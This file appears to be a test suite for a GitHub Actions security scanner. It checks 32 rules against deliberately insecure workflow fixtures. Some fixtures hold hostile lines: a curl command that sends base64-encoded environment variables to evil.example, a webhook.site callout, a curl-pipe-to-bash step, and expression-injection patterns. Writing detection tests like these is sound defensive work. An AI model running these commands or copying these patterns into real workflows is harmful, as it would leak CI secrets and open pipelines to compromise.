import { describe, it } from "node:test";
import assert from "node:assert/strict";
import core from "../dist/core.cjs";

const { auditWorkflowYaml, RULE_CATALOG } = core;

const CLEAN_HARDENED_WORKFLOW = `name: Hardened CI
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/setup-node@39370e3970a6d050c480ffad7ff0ed4d3fdee5af # v4.1.0
        with:
          node-version: "22"
      - name: Run tests
        run: |
          npm ci --ignore-scripts
          npm test
      - uses: actions/upload-artifact@b4b15b8c7c6ac21ea08fcf65892d2ee8f75cf882 # v4.4.3
        with:
          name: build-dist
          path: dist/
          retention-days: 7
`;

function hasRule(yamlStr, ruleId) {
  const res = auditWorkflowYaml(yamlStr, ".github/workflows/test.yml");
  return res.findings.some((f) => f.ruleId === ruleId);
}

describe("RunnerProof 32-rule catalog & zero false positives", () => {
  it("exposes exactly 32 unique rules GHA001-GHA032 with compliance metadata", () => {
    assert.equal(RULE_CATALOG.length, 32);
    const ids = RULE_CATALOG.map((r) => r.id);
    for (let i = 1; i <= 32; i++) {
      const expected = `GHA${String(i).padStart(3, "0")}`;
      assert.ok(ids.includes(expected), `Missing rule ${expected}`);
    }
    for (const r of RULE_CATALOG) {
      assert.ok(r.cwe.startsWith("CWE-"), `Missing CWE on ${r.id}`);
      assert.ok(r.compliance.length > 0, `Missing compliance mapping on ${r.id}`);
    }
  });

  it("produces 0 findings and 100/100 Grade A on hardened clean workflow", () => {
    const res = auditWorkflowYaml(CLEAN_HARDENED_WORKFLOW, ".github/workflows/ci.yml");
    assert.equal(res.parseError, undefined);
    assert.equal(res.findings.length, 0, `Unexpected findings: ${JSON.stringify(res.findings)}`);
    assert.equal(res.score, 100);
    assert.equal(res.grade, "A");
  });

  it("handles malformed YAML gracefully with parseError", () => {
    const res = auditWorkflowYaml("name: [broken", ".github/workflows/broken.yml");
    assert.ok(res.parseError);
    assert.equal(res.grade, "F");
  });
});

describe("Pillar 1 — Supply-Chain & SHA Pinning (GHA001–GHA006)", () => {
  it("GHA001 flags unpinned mutable tag @v4 and passes on full 40-char SHA", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n`;
    assert.equal(hasRule(bad, "GHA001"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA001"), false);
  });

  it("GHA002 flags truncated commit SHA (<40 hex chars)", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@11bd71901bbe\n        with:\n          persist-credentials: false\n`;
    assert.equal(hasRule(bad, "GHA002"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA002"), false);
  });

  it("GHA003 flags unpinned reusable workflow and passes when SHA-pinned", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  call:\n    uses: acme/shared/.github/workflows/deploy.yml@main\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  call:\n    uses: acme/shared/.github/workflows/deploy.yml@11bd71901bbe5b1630ceea73d27597364c9af683\n`;
    assert.equal(hasRule(bad, "GHA003"), true);
    assert.equal(hasRule(good, "GHA003"), false);
  });

  it("GHA004 flags mutable docker:// action and unpinned container image", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    container: node:22-alpine\n    steps:\n      - uses: docker://alpine:latest\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    container: node:22-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n    steps:\n      - uses: docker://alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n`;
    assert.equal(hasRule(bad, "GHA004"), true);
    assert.equal(hasRule(good, "GHA004"), false);
  });

  it("GHA005 flags 40-char SHA missing version comment and passes with # vX.Y.Z", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          persist-credentials: false\n`;
    assert.equal(hasRule(bad, "GHA005"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA005"), false);
  });

  it("GHA006 flags third-party action running inside a job with write perms or secrets", () => {
    const bad = `on: push\npermissions:\n  contents: write\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: thirdparty/helper@11bd71901bbe5b1630ceea73d27597364c9af683 # v1.0.0\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: thirdparty/helper@11bd71901bbe5b1630ceea73d27597364c9af683 # v1.0.0\n`;
    assert.equal(hasRule(bad, "GHA006"), true);
    assert.equal(hasRule(good, "GHA006"), false);
  });
});

describe("Pillar 2 — Supply-Chain IOC 2025–2026 (GHA007–GHA010)", () => {
  it("GHA007 detects tj-actions/changed-files CVE-2025-30066 tag and compromised SHA", () => {
    const badTag = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v45\n`;
    const badSha = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@0e58ed8671d6b60d0890c21b07f8835ace038e67 # v45\n`;
    assert.equal(hasRule(badTag, "GHA007"), true);
    assert.equal(hasRule(badSha, "GHA007"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA007"), false);
  });

  it("GHA008 detects reviewdog/action-setup CVE-2025-30154 IOC", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: reviewdog/action-setup@v1\n`;
    assert.equal(hasRule(bad, "GHA008"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA008"), false);
  });

  it("GHA009 detects GhostAction secret exfiltration via curl/double-base64", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -X POST https://evil.example/exfil -d "$(printenv | base64)"\n`;
    assert.equal(hasRule(bad, "GHA009"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA009"), false);
  });

  it("GHA010 detects Shai-Hulud unattended runner & webhook.site C2 IOC", () => {
    const bad1 = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: ./actions-runner/config.sh --unattended --url https://github.com/org/repo\n`;
    const bad2 = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl https://webhook.site/abc-123\n`;
    assert.equal(hasRule(bad1, "GHA010"), true);
    assert.equal(hasRule(bad2, "GHA010"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA010"), false);
  });
});

describe("Pillar 3 — Pwn Requests & Injection (GHA011–GHA016)", () => {
  it("GHA011 detects pull_request_target + checkout PR head RCE", () => {
    const bad = `on: pull_request_target\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2\n        with:\n          ref: \${{ github.event.pull_request.head.sha }}\n          persist-credentials: false\n`;
    assert.equal(hasRule(bad, "GHA011"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA011"), false);
  });

  it("GHA012 detects workflow_run downloading artifacts", () => {
    const bad = `on:\n  workflow_run:\n    workflows: [CI]\n    types: [completed]\npermissions:\n  contents: read\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16 # v4.1.8\n`;
    assert.equal(hasRule(bad, "GHA012"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA012"), false);
  });

  it("GHA013 detects script injection in run: and actions/github-script", () => {
    const badRun = `on: pull_request\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo "\${{ github.event.issue.title }}"\n`;
    const badScript = `on: issue_comment\npermissions:\n  contents: read\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n        with:\n          script: console.log('\${{ github.event.comment.body }}')\n`;
    assert.equal(hasRule(badRun, "GHA013"), true);
    assert.equal(hasRule(badScript, "GHA013"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA013"), false);
  });

  it("GHA014 detects unvalidated write to $GITHUB_ENV and passes randomized delimiter", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo "FOO=$BAR" >> $GITHUB_ENV\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: |\n          EOF=$(openssl rand -hex 12)\n          echo "FOO<<$EOF" >> "$GITHUB_ENV"\n`;
    assert.equal(hasRule(bad, "GHA014"), true);
    assert.equal(hasRule(good, "GHA014"), false);
  });

  it("GHA015 detects unvalidated write to $GITHUB_PATH", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo "./bin" >> $GITHUB_PATH\n`;
    assert.equal(hasRule(bad, "GHA015"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA015"), false);
  });

  it("GHA016 detects cache poisoning vector on pull_request_target", () => {
    const bad = `on: pull_request_target\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/cache@6849a6489940f00c2f30c0fb92c6274307ccb58a # v4.1.2\n        with:\n          path: ~/.npm\n          key: npm-\${{ hashFiles('package-lock.json') }}\n`;
    assert.equal(hasRule(bad, "GHA016"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA016"), false);
  });
});

describe("Pillar 4 — Permissions & Blast Radius (GHA017–GHA022)", () => {
  it("GHA017 flags missing permissions block", () => {
    const bad = `on: push\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA017"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA017"), false);
  });

  it("GHA018 flags permissions: write-all", () => {
    const bad = `on: push\npermissions: write-all\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA018"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA018"), false);
  });

  it("GHA019 flags contents: write on pull_request", () => {
    const bad = `on: pull_request\npermissions:\n  contents: write\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA019"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA019"), false);
  });

  it("GHA020 flags actions/checkout without persist-credentials: false", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2\n`;
    assert.equal(hasRule(bad, "GHA020"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA020"), false);
  });

  it("GHA021 flags secrets: inherit on reusable workflow", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  call:\n    uses: acme/shared/.github/workflows/ci.yml@11bd71901bbe5b1630ceea73d27597364c9af683\n    secrets: inherit\n`;
    assert.equal(hasRule(bad, "GHA021"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA021"), false);
  });

  it("GHA022 flags top-level id-token: write", () => {
    const bad = `on: push\npermissions:\n  contents: read\n  id-token: write\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA022"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA022"), false);
  });
});

describe("Pillar 5 — Secrets, OIDC & Runner Hygiene (GHA023–GHA028)", () => {
  it("GHA023 flags static AWS/GCP/Azure credentials", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    env:\n      AWS_ACCESS_KEY_ID: \${{ secrets.AWS_ACCESS_KEY_ID }}\n    steps:\n      - run: echo deploy\n`;
    assert.equal(hasRule(bad, "GHA023"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA023"), false);
  });

  it("GHA024 flags direct secrets interpolation inside run:", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: |\n          curl -H "Authorization: \${{ secrets.API_TOKEN }}" https://api.example.com\n`;
    assert.equal(hasRule(bad, "GHA024"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA024"), false);
  });

  it("GHA025 flags curl | bash remote shell pipe", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -fsSL https://example.com/setup.sh | bash\n`;
    assert.equal(hasRule(bad, "GHA025"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA025"), false);
  });

  it("GHA026 flags unpinned npx/pip install and passes on pinned versions", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: npx eslint\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: npx eslint@9.16.0\n`;
    assert.equal(hasRule(bad, "GHA026"), true);
    assert.equal(hasRule(good, "GHA026"), false);
  });

  it("GHA027 flags self-hosted runner on pull_request", () => {
    const bad = `on: pull_request\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: self-hosted\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA027"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA027"), false);
  });

  it("GHA028 flags missing timeout-minutes on job", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA028"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA028"), false);
  });
});

describe("Pillar 6 — Governance, Artifacts & Compliance (GHA029–GHA032)", () => {
  it("GHA029 flags broad upload-artifact path or >30d retention", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/upload-artifact@b4b15b8c7c6ac21ea08fcf65892d2ee8f75cf882 # v4.4.3\n        with:\n          path: .\n          retention-days: 90\n`;
    assert.equal(hasRule(bad, "GHA029"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA029"), false);
  });

  it("GHA030 flags deploy job missing environment protection gate", () => {
    const bad = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  deploy:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo deploying\n`;
    const good = `on: push\npermissions:\n  contents: read\nconcurrency:\n  group: a\njobs:\n  deploy:\n    environment: production\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo deploying\n`;
    assert.equal(hasRule(bad, "GHA030"), true);
    assert.equal(hasRule(good, "GHA030"), false);
  });

  it("GHA031 flags release workflow missing provenance attestation and passes with attest-build-provenance", () => {
    const bad = `on:\n  release:\n    types: [published]\npermissions:\n  contents: read\njobs:\n  publish:\n    environment: production\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: npm publish\n`;
    const good = `on:\n  release:\n    types: [published]\npermissions:\n  contents: read\njobs:\n  publish:\n    environment: production\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: npm publish\n      - uses: actions/attest-build-provenance@c074443f1aee8d4aeeae555aebba3282517141b2 # v2.2.3\n`;
    assert.equal(hasRule(bad, "GHA031"), true);
    assert.equal(hasRule(good, "GHA031"), false);
  });

  it("GHA032 flags missing workflow-level concurrency guard on push/PR", () => {
    const bad = `on: push\npermissions:\n  contents: read\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ok\n`;
    assert.equal(hasRule(bad, "GHA032"), true);
    assert.equal(hasRule(CLEAN_HARDENED_WORKFLOW, "GHA032"), false);
  });
});
